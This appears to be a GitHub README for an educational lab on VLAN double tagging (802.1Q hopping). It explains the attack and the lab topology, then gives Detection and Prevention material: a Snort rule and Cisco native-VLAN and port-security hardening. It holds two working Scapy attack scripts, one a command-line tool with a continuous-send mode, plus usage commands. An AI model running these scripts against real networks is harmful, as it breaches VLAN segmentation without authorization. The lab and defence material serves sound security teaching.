# VLAN Double Tagging Attack

![Network Security](https://img.shields.io/badge/Security-Network-red)
![VLAN](https://img.shields.io/badge/Attack-Double%20Tagging-orange)
![Protocol](https://img.shields.io/badge/Protocol-802.1Q-blue)

A comprehensive demonstration of VLAN hopping via Double Tagging (802.1Q) attack for educational and authorized penetration testing purposes.

## 📋 Table of Contents

- [Overview](#overview)
- [Network Topology](#network-topology)
- [Attack Methodology](#attack-methodology)
- [Prerequisites](#prerequisites)
- [Installation](#installation)
- [Attack Demonstration](#attack-demonstration)
- [Traffic Analysis](#traffic-analysis)
- [Detection and Prevention](#detection-and-prevention)
- [Legal Disclaimer](#legal-disclaimer)

## 🔍 Overview

VLAN Double Tagging is a Layer 2 attack that exploits how switches process 802.1Q VLAN tags, particularly on native VLANs. Unlike switch spoofing, this attack allows one-way communication into target VLANs without establishing a trunk.

### How Double Tagging Works

1. **Attacker crafts packet with TWO 802.1Q tags:**
   - Outer tag: Native VLAN (e.g., VLAN 10)
   - Inner tag: Target VLAN (e.g., VLAN 20)

2. **First switch processes frame:**
   - Strips outer tag (native VLAN behavior)
   - Forwards with inner tag intact

3. **Second switch receives frame:**
   - Reads inner tag
   - Delivers to target VLAN

4. **Result:** One-way access to unauthorized VLAN

### Attack Limitations

⚠️ **One-way only** - Can send but not receive replies  
⚠️ **Blind attack** - No return traffic  
⚠️ **Requires multi-switch topology**  
⚠️ **Must be on native VLAN**

## 🗺️ Network Topology

![Network Topology](./Topology.png)

**Network Setup:**
- **Switch 1:** Access switch with native VLAN 10
- **Switch 2:** Distribution switch
- **Attacker:** Kali Linux on VLAN 10 (native VLAN)
- **Target:** Server on VLAN 20
- **Trunk Link:** Between switches carrying multiple VLANs

**Key Configuration:**
```
Attacker (VLAN 10) → SW1 (strips outer tag) → SW2 (reads inner tag) → Target (VLAN 20)
```

## ⚙️ Prerequisites

### Software Requirements
```bash
# Required packages
- Python 3.x
- Scapy (packet crafting)
- tcpdump (traffic capture)
- Wireshark (traffic analysis)
- ethtool (interface verification)
```

### Network Requirements
- Attacker must be on the native VLAN of trunk link
- Multi-switch topology (minimum 2 switches)
- Native VLAN traffic untagged on trunk
- Target VLAN exists on downstream switches

### Attack Prerequisites Checklist
- ✅ Connected to native VLAN
- ✅ Know target VLAN ID
- ✅ Know target IP address
- ✅ Multi-switch environment
- ✅ Native VLAN untagged on trunk

## 📦 Installation

### 1. Clone Repository
```bash
git clone https://github.com/yourusername/vlan-double-tagging.git
cd vlan-double-tagging
```

### 2. Install Dependencies
```bash
# Update package list
sudo apt update

# Install required tools
sudo apt install -y python3 python3-pip tcpdump wireshark ethtool

# Install Scapy
sudo pip3 install scapy

# Verify installations
python3 -c "from scapy.all import *; print('Scapy installed successfully')"
tcpdump --version
```

### 3. Verify Network Setup
```bash
# Check interface
ip link show eth0

# Verify you're on native VLAN (typically no VLAN tag visible)
sudo tcpdump -i eth0 -e -c 10

# Check connectivity
ping -c 4 <gateway>
```

## 🎯 Attack Demonstration

### Phase 1: Initial State (Before Attack)

![Before Attack](./Attack.png)

**Initial Configuration:**
- Attacker on VLAN 10 (native VLAN)
- Cannot communicate with VLAN 20
- Standard network segmentation in place
- All traffic properly isolated

**Verify Initial State:**
```bash
# Check current VLAN
ip addr show eth0

# Attempt to reach VLAN 20 (should fail)
ping -c 4 192.168.20.100
# Result: Network unreachable or timeout
```

### Phase 2: Attack Execution

![During Attack](./Attack-1.png)

**Attack Script - `double_tag_attack.py`:**

```python
#!/usr/bin/env python3
"""
VLAN Double Tagging Attack
Use only in authorized lab environments!
"""

from scapy.all import *
import sys

def double_tag_attack(interface, native_vlan, target_vlan, target_ip, count=10):
    """
    Execute VLAN double tagging attack
    
    Args:
        interface: Network interface (e.g., 'eth0')
        native_vlan: Native VLAN ID (outer tag) 
        target_vlan: Target VLAN ID (inner tag)
        target_ip: Destination IP in target VLAN
        count: Number of packets to send
    """
    
    print(f"""
╔════════════════════════════════════════╗
║   VLAN Double Tagging Attack Tool     ║
╚════════════════════════════════════════╝

[*] Configuration:
    Interface     : {interface}
    Native VLAN   : {native_vlan}
    Target VLAN   : {target_vlan}
    Target IP     : {target_ip}
    Packet Count  : {count}

[*] Attack Vector:
    Layer 1: Outer tag (VLAN {native_vlan}) - stripped by SW1
    Layer 2: Inner tag (VLAN {target_vlan}) - processed by SW2
    """)
    
    # Craft double-tagged packet
    packet = (
        Ether(dst="ff:ff:ff:ff:ff:ff") /
        Dot1Q(vlan=native_vlan) /      # Outer tag (native VLAN)
        Dot1Q(vlan=target_vlan) /      # Inner tag (target VLAN)
        IP(dst=target_ip) /
        ICMP(type=8, code=0) /
        Raw(load="Double Tag Attack - Payload Data " * 5)
    )
    
    # Display packet structure
    print("[*] Packet Structure:")
    print("="*50)
    packet.show()
    print("="*50)
    
    # Send packets
    print(f"\n[*] Sending {count} double-tagged packets...")
    print("[*] Attack in progress...\n")
    
    for i in range(count):
        sendp(packet, iface=interface, verbose=False)
        print(f"    [+] Packet {i+1}/{count} sent")
        time.sleep(0.5)
    
    print("\n[✓] Attack completed!")
    print("[!] Note: This is a ONE-WAY attack - no replies will be received")
    print("[!] Check target system logs or use packet capture to verify\n")

if __name__ == "__main__":
    # Configuration
    INTERFACE = "eth0"
    NATIVE_VLAN = 10        # Your current VLAN (must be native VLAN)
    TARGET_VLAN = 20        # VLAN you want to reach
    TARGET_IP = "192.168.20.100"  # Host in target VLAN
    PACKET_COUNT = 10
    
    print("[!] WARNING: Use only on authorized networks!")
    print("[!] Unauthorized access is illegal.\n")
    
    # Verify running as root
    if os.geteuid() != 0:
        print("[ERROR] This script must be run as root!")
        sys.exit(1)
    
    # Launch attack
    try:
        double_tag_attack(INTERFACE, NATIVE_VLAN, TARGET_VLAN, TARGET_IP, PACKET_COUNT)
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
    except Exception as e:
        print(f"[ERROR] Attack failed: {e}")
```

**Execute Attack:**
```bash
# Make script executable
chmod +x double_tag_attack.py

# Run attack
sudo python3 double_tag_attack.py
```

**Expected Output:**
```
╔════════════════════════════════════════╗
║   VLAN Double Tagging Attack Tool     ║
╚════════════════════════════════════════╝

[*] Configuration:
    Interface     : eth0
    Native VLAN   : 10
    Target VLAN   : 20
    Target IP     : 192.168.20.100
    Packet Count  : 10

[*] Sending 10 double-tagged packets...
    [+] Packet 1/10 sent
    [+] Packet 2/10 sent
    ...
[✓] Attack completed!
```

### Phase 3: Traffic Analysis with Wireshark

![Wireshark Analysis](./Wireshark.png)

**Wireshark Capture Details:**

**Packet Structure Visible:**
```
Frame 1: 102 bytes on wire
Ethernet II, Src: Attacker_MAC, Dst: Broadcast
    802.1Q Virtual LAN, PRI: 0, CFI: 0, ID: 10  ← Outer tag
    802.1Q Virtual LAN, PRI: 0, CFI: 0, ID: 20  ← Inner tag
Internet Protocol Version 4, Src: 192.168.10.50, Dst: 192.168.20.100
Internet Control Message Protocol
    Type: 8 (Echo Request)
    Code: 0
    Data (50 bytes)
```

**Key Observations:**
1. Two 802.1Q headers visible
2. Outer tag matches native VLAN (10)
3. Inner tag matches target VLAN (20)
4. ICMP echo request destined for target VLAN
5. Source IP from attacker's VLAN

## 🔬 Advanced Attack Scripts

### Interactive Attack Tool

```python
#!/usr/bin/env python3
"""
Interactive VLAN Double Tagging Tool
"""

from scapy.all import *
import argparse

class DoubleTagAttacker:
    def __init__(self, interface):
        self.interface = interface
        
    def craft_packet(self, native_vlan, target_vlan, dst_ip, payload_type="icmp"):
        """Craft double-tagged packet"""
        
        base = Ether(dst="ff:ff:ff:ff:ff:ff") / \
               Dot1Q(vlan=native_vlan) / \
               Dot1Q(vlan=target_vlan)
        
        if payload_type == "icmp":
            packet = base / IP(dst=dst_ip) / ICMP()
        elif payload_type == "udp":
            packet = base / IP(dst=dst_ip) / UDP(dport=53) / Raw(load="DNS Query")
        elif payload_type == "tcp":
            packet = base / IP(dst=dst_ip) / TCP(dport=80, flags="S")
        else:
            packet = base / IP(dst=dst_ip) / Raw(load="Custom Payload")
            
        return packet
    
    def send_attack(self, packet, count=1, interval=0.5):
        """Send attack packets"""
        print(f"[*] Sending {count} packets on {self.interface}")
        sendp(packet, iface=self.interface, count=count, inter=interval, verbose=True)
        
    def continuous_attack(self, packet, duration=10):
        """Send packets continuously for specified duration"""
        print(f"[*] Continuous attack for {duration} seconds")
        sendp(packet, iface=self.interface, loop=1, verbose=True, timeout=duration)

def main():
    parser = argparse.ArgumentParser(description="VLAN Double Tagging Attack Tool")
    parser.add_argument("-i", "--interface", required=True, help="Network interface")
    parser.add_argument("-n", "--native", type=int, required=True, help="Native VLAN ID")
    parser.add_argument("-t", "--target", type=int, required=True, help="Target VLAN ID")
    parser.add_argument("-d", "--destination", required=True, help="Target IP address")
    parser.add_argument("-p", "--payload", choices=["icmp", "udp", "tcp", "raw"], 
                       default="icmp", help="Payload type")
    parser.add_argument("-c", "--count", type=int, default=10, help="Packet count")
    parser.add_argument("--continuous", type=int, help="Continuous attack (seconds)")
    
    args = parser.parse_args()
    
    # Create attacker
    attacker = DoubleTagAttacker(args.interface)
    
    # Craft packet
    packet = attacker.craft_packet(args.native, args.target, 
                                   args.destination, args.payload)
    
    # Display packet
    print("\n[*] Crafted Packet:")
    packet.show()
    
    # Launch attack
    if args.continuous:
        attacker.continuous_attack(packet, args.continuous)
    else:
        attacker.send_attack(packet, args.count)
    
    print("\n[✓] Attack completed!")

if __name__ == "__main__":
    main()
```

**Usage Examples:**
```bash
# ICMP attack
sudo python3 interactive_attack.py -i eth0 -n 10 -t 20 -d 192.168.20.100 -c 20

# UDP attack
sudo python3 interactive_attack.py -i eth0 -n 10 -t 20 -d 192.168.20.100 -p udp

# Continuous attack for 30 seconds
sudo python3 interactive_attack.py -i eth0 -n 10 -t 20 -d 192.168.20.100 --continuous 30
```

## 📊 Traffic Analysis and Verification

### Capture Attack Traffic

```bash
# On attacker machine - capture outgoing packets
sudo tcpdump -i eth0 -e -vv -w double_tag_attack.pcap

# Filter for double-tagged frames
sudo tcpdump -i eth0 -e 'vlan and vlan' -c 20
```

### Analyze in Wireshark

**Wireshark Display Filters:**
```
# Show double-tagged frames
vlan && vlan

# Filter by specific VLANs
vlan.id == 10 && vlan.id == 20

# Show only your attack packets
vlan.id == 10 && vlan.id == 20 && icmp
```

### Verify on Target System

```bash
# On target machine (VLAN 20) - monitor incoming traffic
sudo tcpdump -i eth0 icmp -vv

# You should see ICMP packets from attacker's IP
# Source: 192.168.10.50 (attacker)
# Note: Replies won't reach attacker (one-way attack)
```

## 🛡️ Detection and Prevention

### Detection Methods

#### 1. Monitor for Double-Tagged Frames

```bash
# Detect double VLAN tags
sudo tcpdump -i eth0 -e -nn 'vlan and vlan'

# Log to file
sudo tcpdump -i eth0 -e 'vlan and vlan' -w double_tag_detected.pcap
```

#### 2. IDS/IPS Signatures

**Snort Rule Example:**
```
alert ip any any -> any any (msg:"Possible VLAN Double Tagging Attack"; 
content:"|81 00|"; depth:2; content:"|81 00|"; distance:2; within:2; 
classtype:attempted-recon; sid:1000001; rev:1;)
```

#### 3. Switch Monitoring

```cisco
! Enable logging
logging buffered informational

! Monitor trunk ports
show interfaces trunk

! Check VLAN violations
show vlan

! Monitor for anomalies
show mac address-table dynamic
```

### Prevention Measures

#### 1. **Never Use VLAN 1 as Native VLAN**

```cisco
! Change native VLAN on all trunks
interface GigabitEthernet0/1
 switchport trunk native vlan 999
```

#### 2. **Use Dedicated Unused Native VLAN**

```cisco
! Create unused VLAN for native traffic
vlan 999
 name NATIVE_UNUSED

! Apply to all trunks
interface range GigabitEthernet0/1-2
 switchport mode trunk
 switchport trunk native vlan 999
 switchport trunk allowed vlan 10,20,30,40
```

#### 3. **Tag Native VLAN Traffic**

```cisco
! Force tagging of native VLAN (modern switches)
vlan dot1q tag native

! Or globally
global vlan dot1q tag native
```

#### 4. **Implement VACLs**

```cisco
! VLAN Access Control List
ip access-list extended PROTECT_VLAN20
 deny ip 192.168.10.0 0.0.0.255 192.168.20.0 0.0.0.255
 permit ip any any

vlan access-map PREVENT_HOPPING 10
 match ip address PROTECT_VLAN20
 action forward

vlan filter PREVENT_HOPPING vlan-list 10,20
```

#### 5. **Port Security**

```cisco
interface GigabitEthernet0/5
 switchport mode access
 switchport access vlan 10
 switchport port-security
 switchport port-security maximum 1
 switchport port-security violation shutdown
 switchport port-security mac-address sticky
```

#### 6. **Private VLANs**

```cisco
! Implement Private VLANs for additional isolation
vlan 100
 private-vlan primary
 private-vlan association 101,102

vlan 101
 private-vlan isolated

vlan 102
 private-vlan community
```

### Hardening Checklist

- ✅ Change native VLAN from default (VLAN 1)
- ✅ Use dedicated unused VLAN for native traffic
- ✅ Tag native VLAN traffic where supported
- ✅ Implement VACLs between sensitive VLANs
- ✅ Disable DTP on access ports
- ✅ Explicitly configure trunk ports
- ✅ Enable port security
- ✅ Monitor for double-tagged frames
- ✅ Deploy IDS/IPS with VLAN hopping signatures
- ✅ Regular security audits of switch configurations

## 🔬 Lab Setup Guide

### GNS3 Topology

**Required Devices:**
- 2x Cisco Switches (C3725 or IOSvL2)
- 1x Kali Linux VM (Attacker)
- 1x Ubuntu/Linux Server (Target)

**Switch 1 Configuration:**
```cisco
! VLANs
vlan 10
 name NATIVE_VLAN
vlan 20
 name TARGET_VLAN

! Access port for attacker
interface GigabitEthernet0/1
 switchport mode access
 switchport access vlan 10

! Trunk to Switch 2
interface GigabitEthernet0/2
 switchport mode trunk
 switchport trunk native vlan 10
 switchport trunk allowed vlan 10,20
```

**Switch 2 Configuration:**
```cisco
! VLANs
vlan 10
 name NATIVE_VLAN
vlan 20
 name TARGET_VLAN

! Trunk from Switch 1
interface GigabitEthernet0/1
 switchport mode trunk
 switchport trunk native vlan 10
 switchport trunk allowed vlan 10,20

! Access port for target
interface GigabitEthernet0/2
 switchport mode access
 switchport access vlan 20
```

**Attacker VM Configuration:**
```bash
# Configure interface
sudo ip addr add 192.168.10.50/24 dev eth0
sudo ip route add default via 192.168.10.1
```

**Target Server Configuration:**
```bash
# Configure interface
sudo ip addr add 192.168.20.100/24 dev eth0
sudo ip route add default via 192.168.20.1

# Monitor for incoming attacks
sudo tcpdump -i eth0 icmp -vv
```

## 📚 Complete Attack Workflow

### Step-by-Step Attack Process

```bash
# 1. Verify you're on native VLAN
ip addr show eth0
# Should show: 192.168.10.x

# 2. Confirm target is unreachable normally
ping -c 4 192.168.20.100
# Should fail: Network unreachable

# 3. Start packet capture (optional)
sudo tcpdump -i eth0 -e -w attack_capture.pcap &

# 4. Launch double tagging attack
sudo python3 double_tag_attack.py

# 5. Verify on target system (if you have access)
# On target: sudo tcpdump -i eth0 icmp
# You should see ICMP packets from 192.168.10.50

# 6. Analyze captured traffic
wireshark attack_capture.pcap
# Filter: vlan && vlan
```

## ⚠️ Legal Disclaimer

**CRITICAL: FOR EDUCATIONAL PURPOSES ONLY**

### Authorized Use
✅ Personal lab environments  
✅ Authorized penetration testing with written permission  
✅ Security training and education  
✅ Controlled research environments  

### Prohibited Activities
❌ Unauthorized network access  
❌ Production systems without permission  
❌ Any illegal or malicious activities  
❌ Violating computer fraud laws  

**By using this code, you agree to:**
1. Only use on networks you own or have explicit authorization to test
2. Comply with all applicable laws and regulations
3. Take full responsibility for your actions
4. Not hold the author liable for misuse

**Unauthorized VLAN hopping is illegal** and can result in criminal prosecution under computer fraud and abuse laws.

## 📚 References

### Documentation
- [IEEE 802.1Q Standard](https://standards.ieee.org/standard/802_1Q-2018.html)
- [Cisco VLAN Security](https://www.cisco.com/c/en/us/support/docs/lan-switching/8021q/17056-741-4.html)
- [SANS VLAN Hopping](https://www.sans.org/reading-room/whitepapers/attacking/vlan-hopping-attack-mitigation-37353)

### Tools
- [Scapy Documentation](https://scapy.readthedocs.io/)
- [Wireshark User Guide](https://www.wireshark.org/docs/)
- [tcpdump Manual](https://www.tcpdump.org/manpages/tcpdump.1.html)

## 🤝 Contributing

Contributions welcome! Areas for improvement:
- Additional attack vectors
- Enhanced detection methods
- Automated defense scripts
- Better documentation

## 📝 License

MIT License - See LICENSE file for details

## 👤 Author

**Your Name**
- GitHub: [@yourusername](https://github.com/yourusername)
- LinkedIn: [Your Profile](https://linkedin.com/in/yourprofile)

## 🙏 Acknowledgments

- Network security community
- Scapy development team
- Educational institutions promoting ethical hacking

---

## 📸 Screenshots Reference

### Network Topology
![Topology](./Topology.png)
*Multi-switch topology showing attacker on native VLAN and target on VLAN 20*

### Attack Phase 1 - Before
![Attack Initial](./Attack.png)
*Initial state - Network segmentation active, attacker isolated to VLAN 10*

### Attack Phase 2 - During
![Attack Execution](./Attack-1.png)
*Double tagging attack in progress - packets with dual 802.1Q tags being sent*

### Wireshark Analysis
![Wireshark Capture](./Wireshark.png)
*Packet capture showing two VLAN tags (10 and 20) in single frame structure*

---

**Remember:** Ethical use only. This is a one-way attack - you can send packets but won't receive replies. Use knowledge responsibly.

**Last Updated:** January 2026  
**Version:** 1.0.0  
**Status:** Educational Tool